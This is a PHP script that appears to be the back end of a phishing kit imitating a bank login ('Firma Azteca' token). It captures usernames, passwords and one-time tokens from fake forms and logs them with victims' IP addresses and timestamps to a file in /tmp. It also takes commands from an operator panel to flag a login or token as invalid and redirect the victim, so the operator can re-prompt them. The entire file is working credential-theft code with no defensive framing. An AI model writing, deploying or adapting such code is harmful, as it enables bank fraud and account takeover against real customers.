<?php
session_start();

$ip_cliente = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'];
if (strpos($ip_cliente, ',') !== false) {
    $ip_parts = explode(',', $ip_cliente);
    $ip_cliente = trim($ip_parts[0]);
}

$ruta = "/tmp/datos.txt";
if (!file_exists($ruta)) {
    @file_put_contents($ruta, "");
}

// Procesamiento por POST (Formularios)
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (isset($_POST['token_completo'])) {
        $token = trim($_POST['token_completo']);
        $usuario = $_SESSION['usuario'] ?? 'No capturado';
        $clave = $_SESSION['clave'] ?? 'No capturada';

        $registro = "Fecha: " . date("Y-m-d H:i:s") . " | IP: " . $ip_cliente . " | Usuario/Cuenta: " . $usuario . " | Clave: " . $clave . " | Firma Azteca / Token: " . $token . " | Estado: Token Recibido\n";
        @file_put_contents($ruta, $registro, FILE_APPEND);

        header("Location: espera.php");
        exit();
    } else {
        $usuario = $_POST['usr'] ?? $_POST['usuario'] ?? $_POST['user'] ?? $_POST['correo'] ?? $_POST['username'] ?? 'Usuario Web';
        $clave = $_POST['pwd'] ?? $_POST['clave'] ?? $_POST['pass'] ?? $_POST['password'] ?? '********';

        $_SESSION['usuario'] = $usuario;
        $_SESSION['clave'] = $clave;
        $_SESSION['ip'] = $ip_cliente;

        $registro = "Fecha: " . date("Y-m-d H:i:s") . " | IP: " . $ip_cliente . " | Usuario/Cuenta: " . $usuario . " | Clave: " . $clave . " | Firma Azteca / Token: Pendiente | Estado: Pendiente Token\n";
        @file_put_contents($ruta, $registro, FILE_APPEND);

        header("Location: acces.php");
        exit();
    }
}

// Controladores por GET (Acciones del panel)
if (isset($_GET['accion'])) {
    $accion = $_GET['accion'];

    if ($accion === 'login_invalido') {
        @file_put_contents("/tmp/estado_login.txt", "invalido");
        header("Location: panel.php");
        exit();
    }
    if ($accion === 'token_invalido') {
        @file_put_contents("/tmp/estado_token.txt", "invalido");
        header("Location: panel.php");
        exit();
    }
}
?>
